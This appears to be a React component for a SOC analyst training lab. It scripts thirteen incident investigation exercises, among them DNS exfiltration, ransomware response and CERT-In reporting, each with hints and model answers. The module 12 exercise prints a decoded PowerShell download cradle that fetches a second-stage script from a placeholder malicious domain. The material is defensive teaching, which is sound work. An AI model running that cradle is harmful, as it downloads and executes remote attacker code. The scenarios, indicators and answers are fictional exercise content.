import React, { useState } from 'react';
import { cn } from '@/lib/utils';
import { enrichTextWithGlossary } from '@/lib/glossaryEnricher';
import {
  Search, CheckCircle, ArrowRight, AlertTriangle, Shield, FileText,
  Clock, Target, Eye, MessageSquare, ChevronDown, ChevronUp
} from 'lucide-react';
import { Badge } from '@/components/ui/badge';
import { Button } from '@/components/ui/button';
import { Textarea } from '@/components/ui/textarea';

interface InvestigationStep {
  title: string;
  instruction: string;
  hint: string;
  expectedAction: string;
}

interface InvestigationScenario {
  title: string;
  severity: 'low' | 'medium' | 'high' | 'critical';
  context: string;
  alertSummary: string;
  steps: InvestigationStep[];
  expectedOutcome: string;
}

// Module-specific investigation scenarios
const MODULE_INVESTIGATIONS: Record<number, InvestigationScenario> = {
  7: {
    title: 'Suspicious Logon Pattern Investigation',
    severity: 'high',
    context: 'SIEM has flagged Event ID 4625 (failed logon) spikes from workstation WKS-FIN-042 targeting the Domain Controller.',
    alertSummary: 'Multiple failed authentication attempts detected — 47 failures in 3 minutes from a single source.',
    steps: [
      { title: 'Identify the Source', instruction: 'Review the Windows Event Log to identify the source IP and account name associated with the failed logons.', hint: 'Look for Event ID 4625 entries — check the "Source Network Address" and "Account Name" fields.', expectedAction: 'Source identified as 10.10.25.42 (WKS-FIN-042), targeting account "svc_backup".' },
      { title: 'Establish Baseline', instruction: 'Check if this authentication pattern is normal for this workstation and account.', hint: 'Compare against the last 30 days — does svc_backup normally authenticate from WKS-FIN-042?', expectedAction: 'Baseline shows svc_backup only authenticates from SRV-BACKUP-01, never from workstations.' },
      { title: 'Check for Lateral Movement', instruction: 'Investigate if the source workstation shows signs of compromise — check process execution and network connections.', hint: 'Look for Event ID 4688 (process creation) and any outbound connections to unusual IPs.', expectedAction: 'Found PowerShell execution (Event ID 4688) spawned by explorer.exe — unusual parent-child relationship.' },
      { title: 'Determine Scope & Escalate', instruction: 'Assess whether this is an isolated event or part of a broader attack. Document findings and make an escalation decision.', hint: 'Check if other workstations show similar patterns. Correlate with EDR alerts.', expectedAction: 'Escalate to L2 — confirmed brute force attempt from potentially compromised workstation.' },
    ],
    expectedOutcome: 'True Positive — Brute force attack from compromised workstation. Escalated to L2 with evidence package.',
  },
  8: {
    title: 'Suspicious DNS Exfiltration Detection',
    severity: 'high',
    context: 'NDR has flagged anomalous DNS query patterns from an internal host — unusually long subdomain strings to an external domain.',
    alertSummary: 'DNS query anomaly: 200+ queries with encoded subdomains to "update-check.suspicious-domain.com" in 10 minutes.',
    steps: [
      { title: 'Analyze DNS Query Pattern', instruction: 'Review the DNS query logs to identify the pattern — are the subdomains base64-encoded or hex-encoded?', hint: 'Long, random-looking subdomains often indicate DNS tunneling for data exfiltration.', expectedAction: 'Queries show base64-encoded subdomains averaging 63 characters — consistent with DNS exfiltration.' },
      { title: 'Identify the Source Host', instruction: 'Determine which internal host is generating these queries and what process is responsible.', hint: 'Cross-reference the source IP with EDR process data.', expectedAction: 'Source: 10.10.30.15 (WKS-MKT-008). Process: svchost.exe with suspicious command line parameters.' },
      { title: 'Check Domain Reputation', instruction: 'Query the suspicious domain against threat intelligence feeds.', hint: 'Check registration date, hosting provider, and any existing IOC matches.', expectedAction: 'Domain registered 3 days ago, hosted on a known bulletproof hosting provider. IOC match found.' },
      { title: 'Containment Decision', instruction: 'Based on findings, recommend containment actions and document the evidence chain.', hint: 'Consider blocking the domain at the proxy and isolating the endpoint.', expectedAction: 'Block domain at DNS/proxy, isolate endpoint, escalate for forensic analysis.' },
    ],
    expectedOutcome: 'True Positive — DNS tunneling exfiltration. Endpoint isolated, domain blocked, escalated to IR team.',
  },
  9: {
    title: 'SIEM Correlation Rule Validation',
    severity: 'medium',
    context: 'A new correlation rule triggered an offense for "Multiple Failed Logins Followed by Success" targeting a VPN gateway.',
    alertSummary: 'Offense #4821: 12 failed VPN logins for user "j.kumar" followed by a successful login from a different geographic location.',
    steps: [
      { title: 'Review the Offense', instruction: 'Open the SIEM offense and review the contributing events — timeline, source IPs, and user context.', hint: 'Check the time gap between failures and success. Look at the geographic locations of the source IPs.', expectedAction: 'Failures from Mumbai IP (consistent with j.kumar), success from Romania IP — geographic anomaly.' },
      { title: 'Validate User Context', instruction: 'Check if j.kumar has any business reason to connect from Romania. Verify with HR/travel records.', hint: 'Check the user\'s normal login patterns and any travel requests.', expectedAction: 'No travel records. j.kumar confirmed in Mumbai office. The successful login is from a compromised credential.' },
      { title: 'Assess Alert Quality', instruction: 'Evaluate whether this correlation rule is effective — is this a true positive or does the rule need tuning?', hint: 'Consider: did the rule catch a real threat? What would reduce false positives?', expectedAction: 'Rule effective — true positive. Suggest adding geographic impossible-travel logic to reduce false positives.' },
      { title: 'Document & Close', instruction: 'Create the incident ticket with classification, evidence, and recommended response actions.', hint: 'Include IOCs, affected user, timeline, and containment recommendations.', expectedAction: 'Incident created. VPN session terminated. Password reset initiated. Credential monitoring enabled.' },
    ],
    expectedOutcome: 'True Positive — Credential compromise detected via geographic anomaly. User credentials rotated.',
  },
  10: {
    title: 'SLA Breach Prevention Exercise',
    severity: 'medium',
    context: 'Three incidents are approaching SLA breach — you have 15 minutes to prioritize and resolve or escalate each.',
    alertSummary: 'Incident queue: Critical (8 min remaining), High (22 min remaining), Medium (45 min remaining).',
    steps: [
      { title: 'Assess Queue Priority', instruction: 'Review all three incidents and determine the optimal processing order based on SLA urgency and business impact.', hint: 'Start with the Critical incident closest to SLA breach. Can any be batch-processed?', expectedAction: 'Priority order: Critical first (8 min SLA), then High, then Medium. Critical involves executive account.' },
      { title: 'Triage Critical Incident', instruction: 'Rapidly triage the Critical incident — classify as TP/FP and take immediate action.', hint: 'Focus on the key indicators. You have 8 minutes — be decisive.', expectedAction: 'Critical: VPN anomaly for CFO account. True positive — escalated to L2 with 4 minutes to spare.' },
      { title: 'Process Remaining Queue', instruction: 'Handle the High and Medium incidents within their SLA windows.', hint: 'Use batch processing for similar alert types. Document efficiently.', expectedAction: 'High: False positive (scheduled scan). Medium: True positive — phishing email quarantined. All within SLA.' },
      { title: 'Update Shift Log', instruction: 'Document all triage decisions, SLA compliance status, and any open items for the next shift.', hint: 'Include decision rationale and any pending follow-up actions.', expectedAction: 'Shift log updated. 3/3 incidents resolved within SLA. Zero breaches.' },
    ],
    expectedOutcome: 'All incidents processed within SLA. Shift log complete with handover-ready documentation.',
  },
  11: {
    title: 'Alert Classification Challenge',
    severity: 'high',
    context: 'You receive 5 alerts in rapid succession. Classify each as True Positive, False Positive, or Benign True Positive.',
    alertSummary: 'Alert queue: port scan, failed login, malware hash, scheduled task creation, VPN from new location.',
    steps: [
      { title: 'Classify Port Scan Alert', instruction: 'A port scan alert triggered from an internal vulnerability scanner IP. Classify this alert.', hint: 'Check if the source IP belongs to the authorized vulnerability scanning team.', expectedAction: 'Benign True Positive — authorized vulnerability scan from approved scanner IP 10.10.5.100.' },
      { title: 'Classify Failed Login Alert', instruction: 'Failed login alert for service account "svc_monitor" on 3 servers. Classify.', hint: 'Check if there was a recent password rotation for service accounts.', expectedAction: 'False Positive — password rotation occurred 2 hours ago. Service accounts not yet updated. IT ticket exists.' },
      { title: 'Classify Malware Hash Alert', instruction: 'EDR flagged a known malware hash (SHA256) on a developer workstation. Classify and act.', hint: 'Verify the hash against threat intelligence. Check if it\'s a legitimate tool or actual malware.', expectedAction: 'True Positive — confirmed Cobalt Strike beacon. Immediate escalation and endpoint isolation.' },
      { title: 'Complete Remaining Classifications', instruction: 'Classify the scheduled task and VPN alerts. Justify each decision.', hint: 'Consider context: who created the scheduled task? Is the VPN location consistent with user travel?', expectedAction: 'Scheduled task: True Positive (persistence mechanism). VPN: False Positive (user on approved travel).' },
    ],
    expectedOutcome: '5/5 alerts classified correctly. 2 True Positives escalated, 1 False Positive tuned, 2 Benign documented.',
  },
  12: {
    title: 'EDR Process Tree Investigation',
    severity: 'critical',
    context: 'EDR flagged a suspicious process chain: Word.exe → cmd.exe → PowerShell.exe → encoded download command.',
    alertSummary: 'Suspicious execution chain on WKS-HR-019: Microsoft Word spawning command shell with encoded PowerShell payload.',
    steps: [
      { title: 'Analyze Process Tree', instruction: 'Examine the full process tree — identify the parent-child relationships and flag anomalies.', hint: 'Word spawning cmd.exe is suspicious. Check the PowerShell command line for encoding.', expectedAction: 'Chain: WINWORD.EXE → cmd.exe /c powershell -enc [base64] — classic macro-based initial access.' },
      { title: 'Decode the Payload', instruction: 'Decode the base64-encoded PowerShell command to understand the attacker\'s intent.', hint: 'Use CyberChef or built-in tools to decode. Look for download cradles or C2 beacons.', expectedAction: 'Decoded: IEX(New-Object Net.WebClient).DownloadString("http://malicious-domain.com/stage2.ps1")' },
      { title: 'Assess Impact', instruction: 'Determine if the payload executed successfully and what damage may have occurred.', hint: 'Check EDR for network connections from PowerShell. Did stage2.ps1 download and execute?', expectedAction: 'Outbound connection to C2 confirmed. Stage 2 downloaded but EDR blocked execution.' },
      { title: 'Containment & Evidence', instruction: 'Isolate the endpoint and preserve forensic evidence for the IR team.', hint: 'Use EDR isolation. Capture memory dump and disk image before remediation.', expectedAction: 'Endpoint isolated via EDR. Memory dump captured. Malicious document preserved. IOCs extracted.' },
    ],
    expectedOutcome: 'True Positive — Macro-based initial access attempt. Endpoint contained. Full evidence package for IR.',
  },
  13: {
    title: 'IOC Enrichment & MITRE Mapping',
    severity: 'high',
    context: 'An alert contains 3 IOCs — map them to MITRE ATT&CK techniques and enrich with threat intelligence.',
    alertSummary: 'IOCs: IP 185.220.101.45, Hash: a1b2c3...d4e5f6, Domain: secure-update-service.net',
    steps: [
      { title: 'Research IP IOC', instruction: 'Query the IP address against threat intelligence feeds. Identify associated campaigns and TTPs.', hint: 'Check VirusTotal, AbuseIPDB, and internal threat intel platform for matches.', expectedAction: 'IP linked to APT28 C2 infrastructure. Previously used in spear-phishing campaigns targeting finance sector.' },
      { title: 'Analyze File Hash', instruction: 'Look up the file hash in threat intelligence databases. Identify malware family and capabilities.', hint: 'Check the hash against MISP, VirusTotal, and internal sandboxing results.', expectedAction: 'Hash matches Cobalt Strike beacon variant. MITRE: T1059.001 (PowerShell), T1071.001 (Web Protocols).' },
      { title: 'Map to MITRE ATT&CK', instruction: 'Create a complete MITRE ATT&CK mapping for all IOCs — identify tactics, techniques, and sub-techniques.', hint: 'Consider the full attack lifecycle: Initial Access, Execution, C2, and potential objectives.', expectedAction: 'Mapped: T1566.001 (Spearphishing), T1059.001 (PowerShell), T1071.001 (HTTP C2), T1041 (Exfiltration).' },
      { title: 'Generate Intel Report', instruction: 'Create a threat intelligence summary with IOCs, TTPs, and recommended detection rules.', hint: 'Include detection signatures, blocking recommendations, and hunting queries.', expectedAction: 'Intel report generated with YARA rules, SIEM detection queries, and firewall block recommendations.' },
    ],
    expectedOutcome: 'Complete threat intelligence report with MITRE mapping, detection rules, and blocking IOCs distributed to SOC.',
  },
  14: {
    title: 'Ransomware IR Lifecycle Execution',
    severity: 'critical',
    context: 'Ransomware indicators detected on 3 endpoints. Execute the full IR lifecycle from detection to recovery.',
    alertSummary: 'File encryption activity detected on SRV-FILE-02, WKS-ACCT-011, WKS-ACCT-015. Ransom note found.',
    steps: [
      { title: 'Detection & Scoping', instruction: 'Confirm the ransomware indicators and determine the blast radius — how many systems are affected?', hint: 'Check EDR for file encryption events, lateral movement indicators, and C2 communication.', expectedAction: '3 confirmed endpoints. Encryption pattern consistent with LockBit variant. No further spread detected.' },
      { title: 'Containment', instruction: 'Isolate affected systems and prevent further spread. What containment actions are appropriate?', hint: 'Network isolation via EDR, firewall blocks on C2, credential reset for affected accounts.', expectedAction: 'Endpoints isolated via EDR. C2 domain blocked at DNS/proxy. Service account passwords reset.' },
      { title: 'Evidence Preservation', instruction: 'Collect and preserve forensic evidence before any remediation begins.', hint: 'Capture memory dumps, disk images, network captures, and ransom notes.', expectedAction: 'Memory dumps captured. Disk images created. Ransom note and encrypted file samples preserved.' },
      { title: 'Recovery & Communication', instruction: 'Initiate recovery from backups and prepare stakeholder communications.', hint: 'Verify backup integrity before restoration. Draft incident summary for leadership.', expectedAction: 'Clean backups verified. Restoration initiated. CERT-In report prepared within 6-hour window.' },
    ],
    expectedOutcome: 'Ransomware contained within 45 minutes. 3 endpoints recovered from backups. CERT-In report filed.',
  },
  15: {
    title: 'SOAR Playbook Execution Exercise',
    severity: 'medium',
    context: 'A phishing alert triggers an automated SOAR playbook. Monitor execution and intervene at decision gates.',
    alertSummary: 'SOAR Playbook "Phishing-Response-v3" triggered for reported phishing email targeting 12 recipients.',
    steps: [
      { title: 'Monitor Playbook Initiation', instruction: 'Review the SOAR playbook stages. What automated actions does it take before requiring human input?', hint: 'Automated steps typically include: email header analysis, URL reputation check, attachment sandboxing.', expectedAction: 'Playbook auto-executed: header analysis (SPF fail), URL reputation (malicious), sandbox (dropper detected).' },
      { title: 'Human Decision Gate 1', instruction: 'The playbook pauses at "Containment Decision" — should it quarantine emails from all 12 recipients?', hint: 'Review the evidence gathered. Are all 12 recipients confirmed targets? Any VIPs?', expectedAction: 'Approved quarantine for all 12. 2 recipients (VP Sales, CFO) already clicked — escalation triggered.' },
      { title: 'Intervention Point', instruction: 'The playbook suggests auto-blocking the sender domain at the email gateway. Should you approve?', hint: 'Check if the sender domain is a compromised legitimate domain or a purely malicious one.', expectedAction: 'Rejected auto-block — sender domain is a compromised vendor. Block specific sender, notify vendor.' },
      { title: 'Review Playbook Effectiveness', instruction: 'After completion, assess: did the playbook reduce response time? What would you tune?', hint: 'Compare automated vs. manual response times. Identify false positive risks in the automation.', expectedAction: 'Playbook reduced MTTR by 68%. Recommendation: add vendor domain allowlist check before blocking.' },
    ],
    expectedOutcome: 'Phishing campaign contained in 8 minutes via SOAR. Playbook tuning recommendations submitted.',
  },
  16: {
    title: 'CERT-In 6-Hour Reporting Exercise',
    severity: 'critical',
    context: 'A confirmed data breach involving customer PII triggers mandatory CERT-In reporting. You have 6 hours.',
    alertSummary: 'Data breach confirmed: 2,400 customer records exposed via SQL injection on customer portal.',
    steps: [
      { title: 'Identify Reporting Obligation', instruction: 'Determine which regulatory frameworks are triggered by this breach.', hint: 'SQL injection exposing PII triggers CERT-In (6h), DPDP Act (72h), and potentially PCI DSS if payment data involved.', expectedAction: 'CERT-In 6-hour reporting, DPDP Act 72-hour notification, ISO 27001 Annex A.16 evidence required.' },
      { title: 'Prepare CERT-In Report', instruction: 'Draft the mandatory incident report using the CERT-In template with all required fields.', hint: 'Include: incident type, affected systems, IOCs, containment actions, and business impact assessment.', expectedAction: 'Report drafted with incident classification, timeline, IOCs, and containment status.' },
      { title: 'Generate Compliance Evidence', instruction: 'Collect evidence artifacts that demonstrate compliance with ISO 27001 controls during the incident.', hint: 'Map your response actions to specific ISO 27001 Annex A controls (A.16 Incident Management).', expectedAction: 'Evidence mapped: A.16.1.2 (Reporting), A.16.1.4 (Assessment), A.16.1.5 (Response). All timestamped.' },
      { title: 'Submit & Document', instruction: 'Submit the CERT-In report and prepare the DPDP Act notification for the Data Protection Board.', hint: 'Verify all mandatory fields are completed. Obtain CISO sign-off before submission.', expectedAction: 'CERT-In report submitted (4h 22m — within SLA). DPDP notification drafted for DPO review.' },
    ],
    expectedOutcome: 'CERT-In report filed within 6 hours. DPDP notification prepared. Full compliance evidence archived.',
  },
  17: {
    title: 'Concurrent Incident Prioritization',
    severity: 'critical',
    context: 'Three incidents arrive simultaneously: phishing campaign, ransomware indicators, and insider threat alert.',
    alertSummary: 'Queue: Phishing (50 recipients, 3 clicked), Ransomware (1 endpoint encrypting), Insider (bulk download).',
    steps: [
      { title: 'Rapid Priority Assessment', instruction: 'Rank the three incidents by business impact and time sensitivity. Which gets immediate attention?', hint: 'Active encryption is time-critical. Phishing scope needs assessment. Insider may be slower-moving.', expectedAction: 'Priority: 1) Ransomware (active encryption), 2) Phishing (3 compromised), 3) Insider (monitoring).' },
      { title: 'Ransomware Containment', instruction: 'Execute immediate containment for the ransomware while maintaining awareness of other incidents.', hint: 'Isolate the endpoint. Check for lateral movement. Set a timer for the other incidents.', expectedAction: 'Endpoint isolated in 3 minutes. No lateral movement detected. Phishing now priority.' },
      { title: 'Phishing Campaign Response', instruction: 'While ransomware is contained, address the phishing campaign — quarantine and assess the 3 who clicked.', hint: 'Mailbox sweep for all 50 recipients. Credential reset for the 3 clickers. Check for payload execution.', expectedAction: 'Emails quarantined. 2 of 3 clickers had no payload execution. 1 credential compromised — reset.' },
      { title: 'Insider Threat Monitoring', instruction: 'Now address the insider alert. Set up enhanced monitoring without alerting the subject.', hint: 'Review DLP logs. Do not confront the employee. Escalate to insider threat team with evidence.', expectedAction: 'DLP shows 2GB download of customer database. Escalated to insider threat team with full evidence.' },
    ],
    expectedOutcome: 'All three incidents managed without SLA breach. Prioritization based on business impact validated.',
  },
  18: {
    title: 'Shift Handover Exercise',
    severity: 'medium',
    context: 'Your 8-hour shift is ending. Prepare a complete handover for the incoming team.',
    alertSummary: 'Shift summary: 142 alerts processed, 3 active incidents, 1 pending escalation, 2 intelligence advisories.',
    steps: [
      { title: 'Prepare Shift Summary', instruction: 'Document all significant events from your shift — incidents, escalations, and pending items.', hint: 'Include: total alerts processed, TP/FP ratio, active incidents with current status, and any SLA concerns.', expectedAction: 'Summary: 142 alerts (18 TP, 3 BTP, 121 FP). 3 active incidents. SLA compliance: 100%.' },
      { title: 'Document Active Incidents', instruction: 'For each active incident, provide current status, next steps, and SLA timer.', hint: 'The incoming team needs to continue exactly where you left off. Zero context loss is the standard.', expectedAction: 'INC-4821: Ransomware contained, awaiting forensics (SLA: 4h remaining). INC-4823: Phishing, 2 pending credential resets.' },
      { title: 'Conduct Verbal Briefing', instruction: 'Prepare the verbal handover briefing covering critical items the incoming shift lead must know.', hint: 'Focus on: what happened, what\'s still active, what\'s expected next, any intelligence advisories.', expectedAction: 'Briefing prepared: 3 key items, 1 intelligence advisory on new phishing campaign targeting finance.' },
      { title: 'Transfer Ownership', instruction: 'Formally transfer case ownership in the incident management system and sign off the shift log.', hint: 'Ensure all cases are assigned to incoming analysts. Verify the incoming lead confirms receipt.', expectedAction: 'All cases transferred. Shift log signed by both outgoing and incoming leads. Handover complete.' },
    ],
    expectedOutcome: 'Zero-context-loss handover completed. Incoming team operational within 15 minutes.',
  },
  19: {
    title: 'SOC L1 Readiness Assessment',
    severity: 'high',
    context: 'Complete a simulated readiness assessment across all six competency domains.',
    alertSummary: 'Assessment: 15 alerts across varying severity levels. Time limit: 90 minutes. Minimum pass: 80%.',
    steps: [
      { title: 'Triage Accuracy Test', instruction: 'Classify 5 alerts as TP/FP/BTP. Document your reasoning for each classification.', hint: 'Review each alert systematically. Check context, baselines, and threat intelligence before classifying.', expectedAction: 'Classifications submitted with evidence-based reasoning for each decision.' },
      { title: 'Investigation Depth Test', instruction: 'Perform a deep investigation on one selected alert — demonstrate thorough evidence collection.', hint: 'Follow the full investigation workflow: initial review, correlation, enrichment, timeline reconstruction.', expectedAction: 'Complete investigation with correlated evidence, IOCs extracted, and MITRE mapping.' },
      { title: 'Escalation Judgment Test', instruction: 'Three alerts require escalation decisions. Demonstrate appropriate judgment for each.', hint: 'Consider: is this within L1 scope? What context does L2 need? Is the escalation timely?', expectedAction: 'Correct escalation decisions for all 3 — with complete context packages for L2.' },
      { title: 'Communication Assessment', instruction: 'Draft a stakeholder update for a Critical incident suitable for the CISO.', hint: 'Executive communication: impact in business terms, current status, expected resolution, and what you need.', expectedAction: 'Clear, concise executive summary with business impact, timeline, and action items.' },
    ],
    expectedOutcome: 'Readiness score calculated across all domains. Gap analysis generated with development recommendations.',
  },
};

interface ModuleInvestigationLabProps {
  moduleId: number;
}

export const ModuleInvestigationLab: React.FC<ModuleInvestigationLabProps> = ({ moduleId }) => {
  const scenario = MODULE_INVESTIGATIONS[moduleId];
  const [currentStep, setCurrentStep] = useState(0);
  const [completedSteps, setCompletedSteps] = useState<Set<number>>(new Set());
  const [notes, setNotes] = useState<Record<number, string>>({});
  const [showHint, setShowHint] = useState<Record<number, boolean>>({});
  const [showExpected, setShowExpected] = useState<Record<number, boolean>>({});

  if (!scenario) {
    return (
      <div className="p-8 text-center text-muted-foreground">
        <Search className="w-8 h-8 mx-auto mb-3 opacity-50" />
        <p className="text-sm">Investigation lab not available for this module.</p>
      </div>
    );
  }

  const severityColors = {
    low: 'text-blue-400 bg-blue-500/10 border-blue-500/30',
    medium: 'text-yellow-400 bg-yellow-500/10 border-yellow-500/30',
    high: 'text-orange-400 bg-orange-500/10 border-orange-500/30',
    critical: 'text-red-400 bg-red-500/10 border-red-500/30',
  };

  const handleComplete = (step: number) => {
    setCompletedSteps(prev => new Set([...prev, step]));
    if (step < scenario.steps.length - 1) setCurrentStep(step + 1);
  };

  return (
    <div className="space-y-6">
      {/* Scenario Header */}
      <div className="rounded-xl border border-border/50 bg-card/50 p-6">
        <div className="flex items-start justify-between mb-3">
          <div className="flex items-center gap-3">
            <div className="p-2 rounded-lg bg-primary/10 border border-primary/20">
              <Search className="w-5 h-5 text-primary" />
            </div>
            <div>
              <h2 className="font-bold text-lg">{scenario.title}</h2>
              <div className="flex items-center gap-2 mt-1">
                <Badge className={cn('text-[10px] border', severityColors[scenario.severity])}>
                  {scenario.severity.toUpperCase()}
                </Badge>
                <span className="text-xs text-muted-foreground">Module {moduleId} Investigation</span>
              </div>
            </div>
          </div>
          <div className="text-right">
            <span className="text-xs text-muted-foreground">Progress</span>
            <p className="text-sm font-bold text-primary">{completedSteps.size}/{scenario.steps.length}</p>
          </div>
        </div>

        <div className="mt-4 p-3 rounded-lg bg-secondary/20 border border-border/30">
          <div className="flex items-center gap-2 mb-1">
            <AlertTriangle className="w-3.5 h-3.5 text-yellow-400" />
            <span className="text-xs font-bold text-yellow-400">ALERT SUMMARY</span>
          </div>
          <p className="text-sm text-foreground/90">{enrichTextWithGlossary(scenario.alertSummary)}</p>
        </div>

        <div className="mt-3 p-3 rounded-lg bg-primary/5 border border-primary/10">
          <div className="flex items-center gap-2 mb-1">
            <FileText className="w-3.5 h-3.5 text-primary" />
            <span className="text-xs font-bold text-primary">CONTEXT</span>
          </div>
          <p className="text-xs text-muted-foreground">{enrichTextWithGlossary(scenario.context)}</p>
        </div>
      </div>

      {/* Investigation Steps */}
      <div className="space-y-3">
        {scenario.steps.map((step, i) => {
          const isActive = currentStep === i;
          const isCompleted = completedSteps.has(i);
          const isLocked = i > currentStep && !isCompleted;

          return (
            <div key={i} className={cn(
              'rounded-xl border transition-all',
              isActive ? 'border-primary/40 bg-card/80 shadow-lg shadow-primary/5' :
              isCompleted ? 'border-green-500/30 bg-green-500/5' :
              'border-border/30 bg-card/20 opacity-60'
            )}>
              <div 
                className="flex items-center gap-3 p-4 cursor-pointer"
                onClick={() => !isLocked && setCurrentStep(i)}
              >
                <div className={cn(
                  'w-8 h-8 rounded-full flex items-center justify-center shrink-0 border',
                  isCompleted ? 'bg-green-500/20 border-green-500/40' :
                  isActive ? 'bg-primary/20 border-primary/40' :
                  'bg-secondary/30 border-border/50'
                )}>
                  {isCompleted ? (
                    <CheckCircle className="w-4 h-4 text-green-400" />
                  ) : (
                    <span className={cn('text-xs font-bold', isActive ? 'text-primary' : 'text-muted-foreground')}>{i + 1}</span>
                  )}
                </div>
                <div className="flex-1">
                  <h4 className={cn('text-sm font-semibold', isCompleted ? 'text-green-400' : '')}>{step.title}</h4>
                  <p className="text-xs text-muted-foreground">{step.instruction}</p>
                </div>
                {isActive && <Target className="w-4 h-4 text-primary animate-pulse" />}
              </div>

              {isActive && (
                <div className="px-4 pb-4 space-y-3">
                  {/* Analyst Notes */}
                  <div>
                    <label className="text-xs font-medium text-muted-foreground flex items-center gap-1.5 mb-1.5">
                      <MessageSquare className="w-3 h-3" /> Your Analysis
                    </label>
                    <Textarea
                      placeholder="Document your findings, observations, and reasoning..."
                      value={notes[i] || ''}
                      onChange={(e) => setNotes(prev => ({ ...prev, [i]: e.target.value }))}
                      className="text-xs min-h-[80px] bg-background/50"
                    />
                  </div>

                  <div className="flex items-center gap-2">
                    {/* Hint Toggle */}
                    <Button
                      variant="outline" size="sm"
                      className="text-xs gap-1.5"
                      onClick={() => setShowHint(prev => ({ ...prev, [i]: !prev[i] }))}
                    >
                      <Eye className="w-3 h-3" />
                      {showHint[i] ? 'Hide Hint' : 'Show Hint'}
                    </Button>

                    {/* Expected Action Toggle */}
                    <Button
                      variant="outline" size="sm"
                      className="text-xs gap-1.5"
                      onClick={() => setShowExpected(prev => ({ ...prev, [i]: !prev[i] }))}
                    >
                      <Shield className="w-3 h-3" />
                      {showExpected[i] ? 'Hide Expected' : 'Senior Analyst View'}
                    </Button>

                    {/* Complete Step */}
                    <Button
                      size="sm"
                      className="text-xs gap-1.5 ml-auto"
                      onClick={() => handleComplete(i)}
                    >
                      <CheckCircle className="w-3 h-3" />
                      Complete Step
                    </Button>
                  </div>

                  {showHint[i] && (
                    <div className="p-3 rounded-lg bg-yellow-500/5 border border-yellow-500/20">
                      <span className="text-[10px] font-bold text-yellow-400 uppercase">Hint</span>
                      <p className="text-xs text-muted-foreground mt-1">{enrichTextWithGlossary(step.hint)}</p>
                    </div>
                  )}

                  {showExpected[i] && (
                    <div className="p-3 rounded-lg bg-green-500/5 border border-green-500/20">
                      <span className="text-[10px] font-bold text-green-400 uppercase">Expected Action</span>
                      <p className="text-xs text-foreground/90 mt-1">{enrichTextWithGlossary(step.expectedAction)}</p>
                    </div>
                  )}
                </div>
              )}
            </div>
          );
        })}
      </div>

      {/* Outcome */}
      {completedSteps.size === scenario.steps.length && (
        <div className="rounded-xl border border-green-500/30 bg-green-500/5 p-5">
          <div className="flex items-center gap-2 mb-2">
            <CheckCircle className="w-5 h-5 text-green-400" />
            <span className="font-bold text-green-400">Investigation Complete</span>
          </div>
          <p className="text-sm text-foreground/90">{enrichTextWithGlossary(scenario.expectedOutcome)}</p>
        </div>
      )}
    </div>
  );
};
